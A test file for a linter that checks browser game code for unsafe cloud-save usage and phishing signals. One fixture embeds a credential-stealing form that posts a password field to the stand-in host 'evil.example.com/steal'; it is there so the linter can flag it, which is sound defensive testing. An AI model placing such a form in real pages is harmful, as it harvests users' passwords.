import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import test from 'node:test';
import { lintGameCloudSafety } from '../shared/game-sdk/cloud-lint.ts';

test('lintGameCloudSafety passes clean checkpoint-based cloud save game', () => {
  const res = lintGameCloudSafety({
    indexHtml: '<!doctype html><html><body><canvas id="game"></canvas></body></html>',
    moduleSources: new Map([
      [
        'src/main.js',
        `
        async function onLevelComplete(cloud, state) {
          await cloud.storage.setJson('progress', state, { summary: 'Level 3 - 420 coins' });
        }
        function update(dt) {
          hero.x += dt * 10;
        }
        requestAnimationFrame(() => update(16));
        `,
      ],
    ]),
  });

  assert.equal(res.passed, true);
  assert.equal(res.diagnostics.length, 0);
  assert.equal(res.stats.cloudWriteCalls, 1);
});

test('CLD001 catches setJson inside requestAnimationFrame, setInterval, and update() loops', () => {
  const res = lintGameCloudSafety({
    moduleSources: new Map([
      [
        'src/loop.js',
        `
        requestAnimationFrame(() => {
          cloud.storage.setJson('progress', { x: 1 });
        });
        setInterval(() => {
          storage.set('progress', '{}');
        }, 500);
        function update() {
          cloud.storage.setJson('progress', { x: 2 });
        }
        `,
      ],
    ]),
  });

  assert.equal(res.passed, false);
  const cld001 = res.diagnostics.filter((d) => d.code === 'CLD001');
  assert.equal(cld001.length, 3);
});

test('CLD002 catches dynamic template/computed slot keys passed to setJson', () => {
  const res = lintGameCloudSafety({
    moduleSources: new Map([
      [
        'src/save.js',
        `
        function saveFrame(i) {
          cloud.storage.setJson(\`frame_\${i}\`, { tick: i });
          cloud.storage.setJson('slot_' + i, { tick: i });
        }
        `,
      ],
    ]),
  });

  assert.equal(res.passed, false);
  const cld002 = res.diagnostics.filter((d) => d.code === 'CLD002');
  assert.equal(cld002.length, 2);
});

test('CLD003 warns on accidental visibility: public and CLD005 warns on HTML summary', () => {
  const res = lintGameCloudSafety({
    moduleSources: new Map([
      [
        'src/save.js',
        `
        function save(cloud) {
          cloud.storage.setJson('progress', { level: 2 }, {
            visibility: 'public',
            summary: '<b>Level 2</b>',
          });
        }
        `,
      ],
    ]),
  });

  // Warnings do not hard-fail unless escalated, but both diagnostics must be emitted
  assert.equal(res.passed, true);
  assert.equal(res.diagnostics.filter((d) => d.code === 'CLD003').length, 1);
  assert.equal(res.diagnostics.filter((d) => d.code === 'CLD005').length, 1);
});

test('CLD004 blocks VibeScamming password inputs and external credential form targets', () => {
  const res = lintGameCloudSafety({
    indexHtml: `
      <!doctype html>
      <html><body>
        <form action="https://evil.example.com/steal">
          <input type="password" name="pw" />
        </form>
        <script>
          const el = document.createElement('input');
          el.type = 'password';
          el.setAttribute('type', 'password');
        </script>
      </body></html>
    `,
    moduleSources: new Map(),
  });

  assert.equal(res.passed, false);
  const cld004 = res.diagnostics.filter((d) => d.code === 'CLD004');
  assert.equal(cld004.length, 4);
  assert.equal(res.stats.phishingSignals, 4);
});

test('offline storage is exempt from cloud write restrictions while password forms stay blocked', () => {
  const moduleSources = new Map([['main.js', 'function update() { storage.setJson(key, pos); }']]);
  assert.equal(lintGameCloudSafety({ moduleSources, cloudStorageEnabled: false }).passed, true);
  assert.equal(lintGameCloudSafety({ moduleSources, cloudStorageEnabled: true }).passed, false);
  const unsafe = lintGameCloudSafety({ moduleSources, cloudStorageEnabled: false, indexHtml: '<input type="password">' });
  assert.deepEqual(unsafe.diagnostics.map((d) => d.code), ['CLD004']);
});

test('cloud-enabled templates keep host storage separate from cloud writes in the same module', () => {
  const sdk = readFileSync(new URL('../templates/games/fruit-bubble-pop/src/sdk.js', import.meta.url), 'utf8');
  const lint = (extra = '') => lintGameCloudSafety({
    cloudStorageEnabled: true,
    moduleSources: new Map([['src/sdk.js', sdk + '\n' + extra]]),
  });
  const template = lint();
  assert.equal(template.passed, true);
  assert.equal(template.stats.cloudWriteCalls, 0);

  const mixed = lint(`
    const storage = getSdk()?.storage;
    function save(storage) { storage.setJson(key, state); }
    function update() { cloud.storage.setJson('progress', state); }
    el.type = 'password';
  `);
  assert.equal(mixed.stats.cloudWriteCalls, 2);
  assert.deepEqual(mixed.diagnostics.map((d) => d.code), ['CLD002', 'CLD001', 'CLD004']);
});
